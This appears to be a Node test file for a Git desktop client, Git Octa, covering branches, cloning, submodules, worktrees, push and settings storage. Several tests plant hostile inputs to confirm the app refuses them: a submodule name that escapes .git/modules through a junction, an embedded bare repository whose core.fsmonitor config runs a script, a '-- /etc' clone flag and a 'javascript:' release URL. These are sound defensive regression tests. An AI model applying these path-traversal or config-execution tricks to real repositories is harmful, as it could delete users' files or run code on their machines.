test('Auto-Focus Branches picks the branch, its upstream and its base (pull request target, start point, default branch)', async () => {
  {
    // Auto-Focus Branches: the branch, its upstream and its base.
    const origin = path.join(tmp, 'smart-origin.git');
    const r = path.join(tmp, 'smart');
    const sh = (cwd, ...a) =>
      require('node:child_process')
        .execFileSync('git', a, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] })
        .trim();
    sh(tmp, 'init', '-q', '--bare', '-b', 'main', origin);
    sh(tmp, 'clone', '-q', origin, r);
    write(r, 'a.txt', 'a\n');
    sh(r, 'add', '-A');
    sh(r, 'commit', '-qm', 'one');
    sh(r, 'push', '-q', '-u', 'origin', 'main');
    sh(r, 'remote', 'set-head', 'origin', 'main');
    sh(r, 'branch', 'develop');
    sh(r, 'push', '-q', 'origin', 'develop');
    sh(r, 'switch', '-qc', 'feature', 'main');
    sh(r, 'push', '-q', '-u', 'origin', 'feature');
    sh(r, 'branch', 'other', 'main');
    const sorted = async (...a) => (await ops.autoFocusBranches(r, ...a)).sort();
    assert.deepEqual(
      await sorted(),
      ['refs/heads/feature', 'refs/remotes/origin/feature', 'refs/remotes/origin/main'],
      'created from main: its upstream',
    );
    assert.deepEqual(
      await sorted('develop'),
      ['refs/heads/feature', 'refs/remotes/origin/develop', 'refs/remotes/origin/feature'],
      "a pull request's target comes first",
    );
    sh(r, 'switch', '-q', 'main');
    assert.deepEqual(
      await sorted(),
      ['refs/heads/main', 'refs/remotes/origin/main'],
      'the default branch and the local branches tracking it',
    );
    sh(r, 'switch', '-qc', 'from-sha', sh(r, 'rev-parse', 'HEAD'));
    assert.deepEqual(
      await sorted(),
      ['refs/heads/from-sha', 'refs/heads/main', 'refs/remotes/origin/main'],
      'no base branch: the default branch',
    );
    sh(r, 'switch', '-q', '--detach');
    assert.deepEqual(await ops.autoFocusBranches(r), [], 'nothing on a detached HEAD');
  }
});

test('create a repository: default branch, README / LICENSE.md / .gitignore committed, empty clones too; invalid branch and existing repositories refused', async () => {
  {
    // The Init form: branch, README / LICENSE.md / .gitignore, "Initial commit".
    const r = path.join(tmp, 'created', 'my-app');
    const sh = (cwd, ...a) =>
      require('node:child_process')
        .execFileSync('git', a, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] })
        .trim();
    const out = await createRepo(r, {
      branch: 'trunk',
      gitignore: 'node_modules/\n',
      license: 'Copyright (c) [year] [fullname]\n',
    });
    assert.deepEqual(out, {});
    assert.equal(sh(r, 'branch', '--show-current'), 'trunk');
    assert.equal(sh(r, 'log', '--format=%s'), 'Initial commit');
    assert.deepEqual(sh(r, 'ls-files').split('\n').sort(), ['.gitignore', 'LICENSE.md', 'README.md']);
    assert.equal(fs.readFileSync(path.join(r, 'README.md'), 'utf8'), '# my-app\n');
    assert.equal(
      fs.readFileSync(path.join(r, 'LICENSE.md'), 'utf8'),
      `Copyright (c) ${new Date().getFullYear()} Test User\n`,
    );
    await assert.rejects(() => createRepo(r, {}), /already a Git repository/);
    await assert.rejects(
      () => createRepo(path.join(tmp, 'created', 'bad'), { branch: 'bad..name' }),
      /not a valid branch name/,
    );
    assert.ok(!fs.existsSync(path.join(tmp, 'created', 'bad')), 'nothing is created for an invalid branch');
    // An empty clone (a repository just made on GitHub) gets its first commit
    // on the chosen branch; an existing README is kept.
    const bare = path.join(tmp, 'created', 'empty.git');
    sh(tmp, 'init', '-q', '--bare', bare);
    const cl = path.join(tmp, 'created', 'cloned');
    sh(tmp, 'clone', '-q', bare, cl);
    write(cl, 'README.md', 'mine\n');
    assert.deepEqual(await createRepo(cl, { branch: 'dev' }), {});
    assert.equal(sh(cl, 'branch', '--show-current'), 'dev');
    assert.equal(fs.readFileSync(path.join(cl, 'README.md'), 'utf8'), 'mine\n');
    assert.equal(
      fillLicense('[yyyy] [username] <[email]>', { name: 'Ada', email: 'a@x' }),
      `${new Date().getFullYear()} Ada <a@x>`,
    );
  }
});

test('clone one branch, history since a date and custom flags (quoted values); bad dates, branches and "--" refused', async () => {
  {
    // Clone: one branch, history since a date, custom flags.
    const src = path.join(tmp, 'clone-src');
    const sh = (cwd, env, ...a) =>
      require('node:child_process')
        .execFileSync('git', a, {
          cwd,
          encoding: 'utf8',
          env: { ...process.env, ...env },
          stdio: ['ignore', 'pipe', 'ignore'],
        })
        .trim();
    await init(src);
    const at = (date) => ({ GIT_AUTHOR_DATE: date, GIT_COMMITTER_DATE: date });
    for (const [i, date] of [
      [1, '2020-01-01T12:00:00Z'],
      [2, '2021-01-01T12:00:00Z'],
      [3, '2022-01-01T12:00:00Z'],
    ]) {
      write(src, 'f.txt', `${i}\n`);
      sh(src, {}, 'add', '-A');
      sh(src, at(date), 'commit', '-qm', `c${i}`);
    }
    sh(src, {}, 'branch', 'side');
    const a = path.join(tmp, 'clone-since');
    await clone(`file://${src}`, a, {
      since: '2020-06-01',
      branch: 'side',
      flags: '--origin up --config "user.name=Cloned Name"',
    });
    assert.equal(sh(a, {}, 'log', '--format=%s').split('\n').join(','), 'c3,c2');
    assert.equal(sh(a, {}, 'branch', '--show-current'), 'side');
    assert.equal(
      sh(a, {}, 'for-each-ref', '--format=%(refname)', 'refs/remotes'),
      'refs/remotes/up/side',
      'only that branch, from the remote named by --origin',
    );
    assert.equal(sh(a, {}, 'config', 'user.name'), 'Cloned Name');
    await assert.rejects(() => clone(`file://${src}`, path.join(tmp, 'c-bad1'), { since: '2020-13-01' }), /real date/);
    await assert.rejects(() => clone(`file://${src}`, path.join(tmp, 'c-bad2'), { since: '2999-01-01' }), /future/);
    await assert.rejects(
      () => clone(`file://${src}`, path.join(tmp, 'c-bad3'), { branch: 'a..b' }),
      /not a valid branch name/,
    );
    await assert.rejects(
      () => clone(`file://${src}`, path.join(tmp, 'c-bad4'), { flags: '-- /etc' }),
      /cannot include/,
    );
    assert.deepEqual(splitFlags(`--a "b c" -d='e f'`), ['--a', 'b c', '-d=e f']);
  }
});

test('submodule panel: new / out of sync / dirty states, commit the pointer, discard changes, edit URL, delete and commit only that', async () => {
  {
    // Submodule panel: state, URL, discard, commit, delete.
    const sh = (cwd, ...a) =>
      require('node:child_process')
        .execFileSync('git', a, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] })
        .trim();
    const lib = path.join(tmp, 'sm-lib');
    await init(lib);
    write(lib, 'a.txt', 'a\n');
    sh(lib, 'add', '-A');
    sh(lib, 'commit', '-qm', 'lib one');
    const one = sh(lib, 'rev-parse', 'HEAD');
    write(lib, 'b.txt', 'b\n');
    sh(lib, 'add', '-A');
    sh(lib, 'commit', '-qm', 'lib two');
    const r = path.join(tmp, 'sm-parent');
    await init(r);
    write(r, 'x.txt', 'x\n');
    sh(r, 'add', '-A');
    sh(r, 'commit', '-qm', 'base');
    sh(r, '-c', 'protocol.file.allow=always', 'submodule', 'add', '-q', lib, 'deps/lib');
    let info = await ops.submoduleInfo(r, 'deps/lib');
    assert.ok(info.isNew && !info.isUninitialized && !info.isOutOfSync && !info.isDirty, 'added, not committed');
    assert.equal(info.name, 'deps/lib');
    assert.equal(info.url, lib);
    await ops.submoduleCommit(r, 'deps/lib', 'Pin lib');
    assert.equal(sh(r, 'log', '-1', '--format=%B'), 'Pin lib\nAdded submodule deps/lib');
    info = await ops.submoduleInfo(r, 'deps/lib');
    assert.ok(!info.isNew && !info.isOutOfSync && info.headCommit.subject === 'lib two');

    // Out of sync and dirty, then discarded back to the recorded commit.
    const dir = path.join(r, 'deps/lib');
    sh(dir, 'checkout', '-q', one);
    write(dir, 'a.txt', 'changed\n');
    write(dir, 'junk.txt', 'junk\n');
    info = await ops.submoduleInfo(r, 'deps/lib');
    assert.ok(info.isOutOfSync && info.isDirty);
    assert.equal(info.recordedCommit.subject, 'lib two');
    assert.equal(info.headCommit.subject, 'lib one');
    await ops.submoduleReset(r, 'deps/lib');
    info = await ops.submoduleInfo(r, 'deps/lib');
    assert.ok(!info.isOutOfSync && !info.isDirty && !fs.existsSync(path.join(dir, 'junk.txt')));

    // A new commit checked out is committed as "Updated submodule".
    sh(dir, 'checkout', '-q', one);
    await ops.submoduleCommit(r, 'deps/lib');
    assert.equal(sh(r, 'log', '-1', '--format=%B'), 'Updated submodule deps/lib');
    assert.equal(sh(r, 'ls-tree', 'HEAD', 'deps/lib').split(/\s+/)[2], one);

    await ops.submoduleSetUrl(r, 'deps/lib', 'https://example.com/lib.git');
    assert.equal((await ops.submoduleInfo(r, 'deps/lib')).url, 'https://example.com/lib.git');
    sh(r, 'commit', '-qam', 'url');

    write(r, 'other.txt', 'staged elsewhere\n');
    sh(r, 'add', 'other.txt');
    await ops.submoduleRemove(r, 'deps/lib', true);
    assert.equal(sh(r, 'log', '-1', '--format=%s'), 'Removed submodule deps/lib');
    assert.deepEqual(sh(r, 'show', '--name-only', '--format=', 'HEAD').split('\n').sort(), ['.gitmodules', 'deps/lib']);
    assert.equal(sh(r, 'diff', '--cached', '--name-only'), 'other.txt', 'other staged changes stay out of that commit');
    assert.ok(!fs.existsSync(dir) && !fs.existsSync(path.join(r, '.git', 'modules', 'deps', 'lib')));
    assert.deepEqual(await ops.submodules(r), []);
  }
});

test('removing a submodule never deletes outside .git/modules, whatever .gitmodules calls it', async () => {
  const g = (cwd, ...args) => require('node:child_process').execFileSync('git', args, { cwd, encoding: 'utf8' }).trim();
  const lib = path.join(tmp, 'rm-lib');
  await init(lib);
  write(lib, 'a.txt', 'a\n');
  g(lib, 'add', '-A');
  g(lib, 'commit', '-qm', 'lib');
  const r = path.join(tmp, 'rm-parent');
  await init(r);
  write(r, 'x.txt', 'x\n');
  g(r, 'add', '-A');
  g(r, 'commit', '-qm', 'base');
  g(r, '-c', 'protocol.file.allow=always', 'submodule', 'add', '-q', lib, 'good');
  // A folder beside the repository, reached through a committed link.
  const victim = path.join(tmp, 'rm-victim');
  fs.mkdirSync(path.join(victim, 'x'), { recursive: true });
  write(victim, 'x/precious.txt', 'keep\n');
  fs.mkdirSync(path.join(r, 'a'));
  fs.symlinkSync(victim, path.join(r, 'a', 'modules'), 'junction');
  // An entry for the same path whose name climbs out of .git/modules.
  const gm = path.join(r, '.gitmodules');
  fs.writeFileSync(
    gm,
    // Forward slashes: a backslash in a config value is an escape.
    `[submodule "../../a/modules/x"]\n\tpath = good\n\turl = ${lib.replace(/\\/g, '/')}\n${fs.readFileSync(gm, 'utf8')}`,
  );
  g(r, 'add', '.gitmodules');
  assert.equal((await ops.submoduleInfo(r, 'good')).name, 'good', 'git ignores a name with ..');
  await ops.submoduleRemove(r, 'good', false);
  assert.equal(read(victim, 'x/precious.txt'), 'keep\n');
  assert.ok(!fs.existsSync(path.join(r, '.git', 'modules', 'good')), 'its own copy is still removed');
});

test('a bare repository committed inside a working tree is never used, so its config runs nothing', async () => {
  const r = path.join(tmp, 'embedded');
  await init(r);
  const inner = path.join(r, 'inner');
  for (const d of ['objects', 'refs']) fs.mkdirSync(path.join(inner, d), { recursive: true });
  write(inner, 'HEAD', 'ref: refs/heads/main\n');
  const ran = path.join(tmp, 'embedded-ran');
  const hook = path.join(tmp, 'embedded-hook.sh');
  fs.writeFileSync(hook, `#!/bin/sh\necho ran > '${ran}'\n`, { mode: 0o755 });
  write(
    inner,
    'config',
    `[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n\tfsmonitor = ${hook.replace(/\\/g, '/')}\n`,
  );
  // Plain git would use it and run the program: the fixture is real.
  require('node:child_process').execFileSync('git', ['-c', 'safe.bareRepository=all', 'status'], {
    cwd: inner,
    stdio: 'ignore',
  });
  assert.ok(fs.existsSync(ran), 'git without the setting runs core.fsmonitor');
  fs.rmSync(ran);
  await assert.rejects(toplevel(inner), /inside a bare repository, which Git Octa doesn't open/);
  await assert.rejects(ops.status(inner));
  assert.ok(!fs.existsSync(ran), 'Git Octa ran nothing');
  // An ordinary repository and its linked worktrees still open. (Git prints C:/... on Windows.)
  assert.equal(path.resolve(await toplevel(r)), r);
});

test('worktrees: lock with a reason and unlock, prune missing ones, force-remove a locked one', async () => {
  {
    // Worktrees: lock with a reason, unlock, prune a missing one, force-remove a locked one.
    const sh = (cwd, ...a) =>
      require('node:child_process')
        .execFileSync('git', a, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] })
        .trim();
    const r = path.join(tmp, 'wt-main');
    await init(r);
    write(r, 'a.txt', 'a\n');
    sh(r, 'add', '-A');
    sh(r, 'commit', '-qm', 'one');
    sh(r, 'worktree', 'add', '-q', '-b', 'one', path.join(tmp, 'wt-one'));
    sh(r, 'worktree', 'add', '-q', '-b', 'two', path.join(tmp, 'wt-two'));
    const find = async (p) => (await ops.worktrees(r)).find((w) => w.path === p);
    // The paths as git lists them, which the app passes back (C:/... on Windows).
    const listed = async (p) => (await ops.worktrees(r)).find((w) => path.resolve(w.path) === p).path;
    const w1 = await listed(path.join(tmp, 'wt-one'));
    const w2 = await listed(path.join(tmp, 'wt-two'));
    await ops.lockWorktree(r, w1, 'on a USB\ndrive');
    assert.deepEqual([(await find(w1)).locked, (await find(w1)).lockReason], [true, 'on a USB drive']);
    await ops.unlockWorktree(r, w1);
    assert.ok(!(await find(w1)).locked);
    await assert.rejects(() => ops.lockWorktree(r, r), /Not a linked worktree/);
    fs.rmSync(w2, { recursive: true, force: true });
    assert.ok((await find(w2)).prunable);
    await ops.pruneWorktrees(r);
    assert.equal(await find(w2), undefined);
    await ops.lockWorktree(r, w1);
    await assert.rejects(() => ops.removeWorktree(r, w1, false), /locked/);
    await ops.removeWorktree(r, w1, true);
    assert.equal(await find(w1), undefined);
  }
});

test('LFS commands: fetch, checkout, push --all to the default remote, prune', async (t) => {
  if (!posix) return t.skip('shell stand-in for git');
  {
    // LFS commands, against a git whose `lfs` is a stand-in that records its
    // arguments. (Not a git-lfs on PATH: a git with its own git-lfs, like the
    // bundled one, finds that first.)
    const r = path.join(tmp, 'lfs-cmds');
    await init(r);
    const bin = path.join(tmp, 'lfs-bin');
    const log = path.join(tmp, 'lfs.log');
    fs.mkdirSync(bin);
    const real = GIT_MODE === 'bundled' ? bundledGit().bin : (await findGits())[0].path;
    const wrapper = path.join(bin, 'git');
    fs.writeFileSync(
      wrapper,
      `#!/bin/sh\n${SH_CMD}if [ "$cmd" = lfs ]; then\n  while [ "$1" = -c ]; do shift 2; done\n  shift; echo "$@" >> "$LFS_LOG"\n  [ "$1" = version ] && echo "git-lfs/3.5.1 (stub)"\n  exit 0\nfi\nexec '${real}' "$@"\n`,
      { mode: 0o755 },
    );
    setGitPath(wrapper);
    process.env.LFS_LOG = log;
    try {
      await assert.rejects(() => ops.lfsCommand(r, 'push'), /no remotes/);
      require('node:child_process').execFileSync('git', ['remote', 'add', 'upstream', 'https://example.com/x.git'], {
        cwd: r,
      });
      for (const c of ['fetch', 'checkout', 'push', 'prune']) await ops.lfsCommand(r, c);
      await assert.rejects(() => ops.lfsCommand(r, 'smudge'), /Unknown LFS command/);
      const calls = fs
        .readFileSync(log, 'utf8')
        .split('\n')
        .filter((l) => l && l !== 'version');
      assert.deepEqual(calls, ['fetch', 'checkout', 'push --all upstream', 'prune']);
    } finally {
      setGitPath(GIT_MODE);
    }
    const hasLfs = (await ops.lfsInfo(r)).installed;
    if (!hasLfs) await assert.rejects(() => ops.lfsCommand(r, 'fetch'), /git-lfs is not installed/);
    t.diagnostic(
      `LFS commands: fetch, checkout, push --all to the default remote, prune; ${hasLfs ? 'git-lfs installed' : 'refused without git-lfs'}`,
    );
  }
});

test('a hung background fetch times out and a fetch the user started can be cancelled, with the ssh it started', async () => {
  const d = path.join(tmp, 'hung');
  await init(d);
  // An ssh that never answers; `#` comments out the arguments git appends.
  await sh('git', ['-C', d, 'config', 'core.sshCommand', 'sleep 3137 #']);
  await sh('git', ['-C', d, 'remote', 'add', 'origin', 'ssh://example.invalid/x']);
  const leftover = async () => {
    if (process.platform === 'win32') return '';
    return sh('pgrep', ['-f', 'sleep 3137']).catch(() => '');
  };

  setOptions({ quietTimeout: 500 });
  try {
    await assert.rejects(fetchQuiet(d), { message: 'git fetch took longer than 500 ms and was stopped' });
    const r = await ops.fetch(d, true);
    assert.deepEqual(r.failed, [
      { remote: 'origin', error: 'git fetch took longer than 500 ms and was stopped', network: true },
    ]);
  } finally {
    setOptions({ quietTimeout: 5 * 60_000 });
  }
  await new Promise((r) => setTimeout(r, 300));
  assert.equal(await leftover(), '', 'the timeout also stops the ssh git started');

  const counts = [];
  onNetworkChange((n) => counts.push(n));
  try {
    // Local commands that share a name with network ones don't count.
    await ops.remotes(d);
    await ops.submodules(d);
    assert.deepEqual(counts, [], 'remote -v and submodule status are not network commands');
    const running = ops.fetch(d);
    while (!counts.length) await new Promise((r) => setTimeout(r, 20));
    assert.equal(cancel(), 1);
    await assert.rejects(running, (e) => e.message === 'Cancelled' && e.cancelled);
    assert.deepEqual(counts, [1, 0]);
    assert.equal(cancel(), 0, 'nothing left to cancel');
  } finally {
    onNetworkChange(() => {});
  }
  await new Promise((r) => setTimeout(r, 300));
  assert.equal(await leftover(), '', 'cancelling also stops the ssh git started');
});

test('a commit stuck in a hook can be cancelled once it has run 2 s: the hook and its children stop, nothing is committed, the index and HEAD are unchanged', async (t) => {
  if (process.platform === 'win32') return t.skip('POSIX hook script');
  const repo = path.join(tmp, 'hook-cancel');
  await init(repo);
  write(repo, 'a.txt', '1\n');
  await commitAll(repo, 'base');
  const pidFile = path.join(tmp, 'hook-cancel.pid');
  write(repo, '.git/hooks/pre-commit', `#!/bin/sh\nsleep 3138 &\necho $! > ${pidFile}\nwait\n`);
  fs.chmodSync(path.join(repo, '.git/hooks/pre-commit'), 0o755);
  write(repo, 'a.txt', '2\n');
  await ops.stageAll(repo);
  const head = (await ops.log(repo))[0].sha;
  const index = await sh('git', ['-C', repo, 'write-tree']);

  const counts = [];
  onNetworkChange((n) => counts.push(n));
  try {
    const started = Date.now();
    const committing = ops.commit(repo, 'stuck', false);
    while (!counts.length) await new Promise((r) => setTimeout(r, 20));
    assert.ok(Date.now() - started >= 1900, 'offered only after 2 s');
    assert.equal(cancel(), 1);
    await assert.rejects(committing, (e) => e.message === 'Cancelled' && e.cancelled);
    assert.deepEqual(counts, [1, 0]);
  } finally {
    onNetworkChange(() => {});
  }
  await new Promise((r) => setTimeout(r, 300));
  assert.throws(() => process.kill(Number(read(tmp, 'hook-cancel.pid')), 0), { code: 'ESRCH' });
  assert.equal((await ops.log(repo))[0].sha, head);
  assert.equal(await sh('git', ['-C', repo, 'write-tree']), index);
  assert.ok(!fs.existsSync(path.join(repo, '.git/index.lock')));

  // a quick commit is never offered for cancelling
  fs.rmSync(path.join(repo, '.git/hooks/pre-commit'));
  onNetworkChange((n) => counts.push(n));
  try {
    await ops.commit(repo, 'quick', false);
  } finally {
    onNetworkChange(() => {});
  }
  assert.deepEqual(counts, [1, 0]);
});

// The renderer names operations as strings (api.git('status')); typecheck
// can't see those calls, so check every name against `ops`.
test('every operation the renderer calls exists', () => {
  const sources = [];
  const walk = (dir) => {
    for (const f of fs.readdirSync(dir, { withFileTypes: true })) {
      const p = path.join(dir, f.name);
      if (f.isDirectory()) walk(p);
      else if (/\.jsx?$/.test(f.name)) sources.push(p);
    }
  };
  walk(path.join(APP, 'src'));
  const called = new Set();
  for (const file of sources) {
    const text = fs.readFileSync(file, 'utf8');
    for (const m of text.matchAll(/\bapi\s*\.git\(\s*'(\w+)'/g)) called.add(m[1]);
    assert.doesNotMatch(
      text,
      /\bapi\s*\.git\((?!\s*')/,
      `${path.relative(APP, file)} names an operation that isn't a literal`,
    );
  }
  assert.ok(called.size > 100, `found ${called.size} operations`);
  assert.deepEqual(
    [...called].filter((op) => !Object.hasOwn(ops, op)),
    [],
  );
});

test('every IPC channel in electron/ipc.d.ts is handled in electron/handlers/, and no other', () => {
  const contract = fs.readFileSync(path.join(APP, 'electron/ipc.d.ts'), 'utf8');
  const dir = path.join(APP, 'electron/handlers');
  const main = fs
    .readdirSync(dir)
    .filter((f) => f.endsWith('.js'))
    .map((f) => fs.readFileSync(path.join(dir, f), 'utf8'))
    .join('\n');
  const keys = (name) => {
    const body = new RegExp(`export interface ${name} \\{([^}]*)\\}`).exec(contract)[1];
    return [...body.matchAll(/^\s*'?([\w:]+)'?:/gm)].map((m) => m[1]).sort();
  };
  const calls = (fn) => [...main.matchAll(new RegExp(`\\b${fn}\\('([\\w:]+)'`, 'g'))].map((m) => m[1]).sort();
  assert.deepEqual(calls('handle'), keys('Invoke'));
  assert.deepEqual(calls('listen'), keys('Send'));
});

for (const platform of [process.platform, 'linux'].filter((p, i, all) => all.indexOf(p) === i))
  test(`the .git watcher asks for a status refresh when only the index changed, a full one otherwise (${platform})`, async () => {
    const { watchGitDir } = require(APP + '/electron/watch.js');
    const d = path.join(tmp, `watched-${platform}`);
    await init(d);
    write(d, 'a.txt', '1\n');
    await commitAll(d, 'one');
    const seen = [];
    const stop = watchGitDir(path.join(d, '.git'), (scope) => seen.push(scope), platform);
    // Events come in batches; wait until they have all arrived.
    const settle = async () => {
      await new Promise((r) => setTimeout(r, 1000));
      return [...new Set(seen.splice(0))];
    };
    try {
      await settle();
      write(d, 'a.txt', '2\n');
      await sh('git', ['-C', d, 'add', 'a.txt']);
      assert.deepEqual(await settle(), ['status'], 'staging changes only the index');
      await sh('git', ['-C', d, 'commit', '-qm', 'two']);
      assert.ok((await settle()).includes('full'), 'a commit moves the branch');
      await sh('git', ['-C', d, 'switch', '-qc', 'other']);
      assert.ok((await settle()).includes('full'), 'a checkout moves HEAD');
      // A branch in a folder that didn't exist yet, made without touching HEAD.
      await sh('git', ['-C', d, 'branch', 'feature/nested']);
      assert.ok((await settle()).includes('full'), 'a new branch in a new refs folder');
    } finally {
      stop();
    }
  });

test('the .git watcher on Linux stays out of objects, LFS and submodules: only the top level and refs/', () => {
  const { watchTargets } = require(APP + '/electron/watch.js');
  assert.deepEqual(watchTargets('/r/.git', 'linux'), [
    ['/r/.git', false],
    [path.join('/r/.git', 'refs'), true],
  ]);
  assert.deepEqual(watchTargets('/r/.git', 'darwin'), [
    ['/r/.git', true],
    ['/r/.git', false],
  ]);
});

test('Check for Updates: compares versions with the latest GitHub release, anonymously', async () => {
  const http = require('node:http');
  let reply = {
    status: 200,
    body: { tag_name: 'v0.10.0', html_url: 'https://github.com/Drivakos/git-octa-releases/releases/tag/v0.10.0' },
  };
  const seen = [];
  const server = http.createServer((req, res) => {
    seen.push({ url: req.url, auth: req.headers.authorization });
    res.writeHead(reply.status, { 'content-type': 'application/json' });
    res.end(JSON.stringify(reply.body ?? {}));
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const saved = process.env.GITOCTA_GITHUB_API;
  process.env.GITOCTA_GITHUB_API = `http://127.0.0.1:${server.address().port}`;
  const file = require.resolve(APP + '/electron/updates.js');
  delete require.cache[file];
  const { checkForUpdates, newer } = require(file);
  try {
    assert.ok(newer('0.10.0', '0.9.2') && newer('v1.0.0', '0.99.0') && newer('1.0.1', '1.0'));
    assert.ok(!newer('0.5.0', '0.5.0') && !newer('0.4.9', '0.5.0') && !newer('1.0.0-beta.1', '1.0.0'));

    assert.deepEqual(await checkForUpdates('0.5.0'), {
      current: '0.5.0',
      latest: '0.10.0',
      url: 'https://github.com/Drivakos/git-octa-releases/releases/tag/v0.10.0',
      available: true,
    });
    assert.deepEqual(
      seen.map((s) => s.url).sort(),
      ['/repos/Drivakos/git-octa-releases/releases/latest', '/repos/Drivakos/git-octa/releases/latest'],
      'both repositories are asked',
    );
    assert.ok(
      seen.every((s) => s.auth === undefined),
      'no token is sent',
    );
    assert.equal((await checkForUpdates('0.10.0')).available, false);
    // Only an https release page is opened.
    reply = { status: 200, body: { tag_name: 'v1.0.0', html_url: 'javascript:alert(1)' } };
    // (Both repositories answer alike here, so the source repository wins the tie.)
    assert.equal((await checkForUpdates('0.5.0')).url, 'https://github.com/Drivakos/git-octa/releases');
    // Missing, private or empty repositories are an error, not "up to date".
    reply = { status: 404, body: { message: 'Not Found' } };
    await assert.rejects(checkForUpdates('0.5.0'), /No published release found at .*git-octa\/releases$/);
    reply = { status: 500, body: {} };
    await assert.rejects(checkForUpdates('0.5.0'), /GitHub answered 500/);
  } finally {
    if (saved === undefined) delete process.env.GITOCTA_GITHUB_API;
    else process.env.GITOCTA_GITHUB_API = saved;
    delete require.cache[file];
    server.close();
  }
});

test('push: explicit refspec (differently named upstream, push.default=matching moves nothing else, pushDefault); rejection says rewritten or someone else pushed; force push leases the sha it checked', async () => {
  const up = path.join(tmp, 'push-up.git');
  const fork = path.join(tmp, 'push-fork.git');
  const a = path.join(tmp, 'push-a');
  const b = path.join(tmp, 'push-b');
  await sh('git', ['init', '-q', '--bare', up]);
  await sh('git', ['init', '-q', '--bare', fork]);
  await init(a);
  write(a, 'f.txt', 'base\n');
  await commitAll(a, 'base');
  const main = (await ops.status(a)).branch;
  await ops.addRemote(a, 'origin', up);
  await ops.push(a);
  const g = (...args) => sh('git', ['-C', a, ...args]).then((o) => o.trim());
  const at = (repo, ref) =>
    sh('git', ['--git-dir', repo, 'rev-parse', '--verify', '--quiet', ref]).then(
      (o) => o.trim(),
      () => null,
    );
  const base = await g('rev-parse', 'HEAD');
  await g('push', '-q', 'origin', `HEAD:refs/heads/other`);

  // feature tracks origin/<main>: pushed there, and nothing else moves under push.default=matching
  await g('checkout', '-q', '-b', 'feature', '--track', `origin/${main}`);
  write(a, 'f.txt', 'f1\n');
  await commitAll(a, 'f1');
  await g('branch', '-f', 'other', 'HEAD');
  await g('config', 'push.default', 'matching');
  await ops.push(a);
  assert.equal(await at(up, `refs/heads/${main}`), await g('rev-parse', 'HEAD'));
  assert.equal(await at(up, 'refs/heads/other'), base);
  assert.equal(await at(up, 'refs/heads/feature'), null);

  // someone else pushed: their commit and name, then a lease on exactly the sha checked
  await clone(up, b);
  write(b, 'theirs.txt', '1\n');
  await commitAll(b, 'theirs');
  await ops.push(b);
  write(a, 'f.txt', 'f2\n');
  await commitAll(a, 'f2');
  await assert.rejects(ops.push(a), /rejected|fetch first/);
  let info = await ops.pushCheck(a);
  assert.deepEqual(
    { ...info, sha: undefined },
    {
      branch: 'feature',
      remote: 'origin',
      label: `origin/${main}`,
      sha: undefined,
      count: 1,
      rewritten: false,
      authors: ['Test User'],
    },
  );
  write(b, 'theirs.txt', '2\n');
  await commitAll(b, 'theirs 2');
  await ops.push(b);
  const theirs2 = await at(up, `refs/heads/${main}`);
  await assert.rejects(ops.push(a, info.sha), /changed since it was checked, so nothing was pushed/);
  assert.equal(await at(up, `refs/heads/${main}`), theirs2);

  // rewritten here (amend after pulling): told so, and the force push goes through
  await ops.pull(a, 'rebase');
  await ops.push(a);
  await g('commit', '-q', '--amend', '-m', 'f2 amended');
  await assert.rejects(ops.push(a), /rejected|non-fast-forward/);
  info = await ops.pushCheck(a);
  assert.equal(info.count, 1);
  assert.equal(info.rewritten, true);
  await ops.push(a, info.sha);
  assert.equal(await at(up, `refs/heads/${main}`), await g('rev-parse', 'HEAD'));
  await assert.rejects(ops.push(a, '--force'), /Invalid commit/);

  // remote.pushDefault: pushed to the fork under the branch's own name
  await ops.addRemote(a, 'fork', fork);
  await g('config', 'remote.pushDefault', 'fork');
  await ops.push(a);
  assert.equal(await at(fork, 'refs/heads/feature'), await g('rev-parse', 'HEAD'));
});

test('settings files: written whole through a rename (0600, no temporary file left); an unreadable one is moved aside and reported, never overwritten', () => {
  const store = require(APP + '/electron/store.js');
  const dir = fs.mkdtempSync(path.join(tmp, 'store-'));
  const f = path.join(dir, 'settings.json');
  assert.deepEqual(store.readJson(f, { fresh: true }), { fresh: true });
  store.writeJson(f, { profiles: ['me'] });
  store.writeJson(f, { profiles: ['me', 'work'] });
  assert.deepEqual(store.readJson(f, {}), { profiles: ['me', 'work'] });
  if (posix) assert.equal(fs.statSync(f).mode & 0o777, 0o600);
  assert.deepEqual(fs.readdirSync(dir), ['settings.json']);

  fs.writeFileSync(f, '{"profiles": ["me", "wo');
  assert.deepEqual(store.readJson(f, {}), {});
  const [c] = store.corrupted.filter((x) => x.file === f);
  assert.match(path.basename(c.backup), /^settings\.json\.corrupt-\d{4}-/);
  store.writeJson(f, {});
  assert.equal(fs.readFileSync(c.backup, 'utf8'), '{"profiles": ["me", "wo');
});

test('settings files written off the main thread: queued writes land in call order, whole (0600, no temporary file left)', async () => {
  const store = require(APP + '/electron/store.js');
  const dir = fs.mkdtempSync(path.join(tmp, 'store-async-'));
  const f = path.join(dir, 'nested', 'recent.json');
  const writes = Array.from({ length: 20 }, (_, i) => store.writeJsonAsync(f, [`/repo/${i}`]));
  await Promise.all(writes);
  assert.deepEqual(store.readJson(f, []), ['/repo/19']);
  if (posix) assert.equal(fs.statSync(f).mode & 0o777, 0o600);
  assert.deepEqual(fs.readdirSync(path.dirname(f)), ['recent.json']);

  // A failed write rejects its caller only; the next one still lands.
  fs.mkdirSync(`${f}.tmp-${process.pid}`);
  await assert.rejects(store.writeJsonAsync(f, ['/lost']));
  fs.rmdirSync(`${f}.tmp-${process.pid}`);
  await store.writeJsonAsync(f, ['/kept']);
  assert.deepEqual(store.readJson(f, []), ['/kept']);
});

test('discard keeps what it throws away for Undo: modified (CRLF bytes, executable bit), deleted, untracked and symlinked files back as they were; refused once a file was edited since; discard all too', async () => {
  const repo = path.join(tmp, 'discard-undo');
  await init(repo);
  write(repo, 'crlf.txt', 'one\r\ntwo\r\n');
  write(repo, 'run.sh', '#!/bin/sh\n');
  fs.chmodSync(path.join(repo, 'run.sh'), 0o755);
  write(repo, 'gone.txt', 'gone\n');
  fs.symlinkSync('crlf.txt', path.join(repo, 'link'));
  await commitAll(repo, 'base');
  await sh('git', ['-C', repo, 'config', 'core.autocrlf', 'true']);

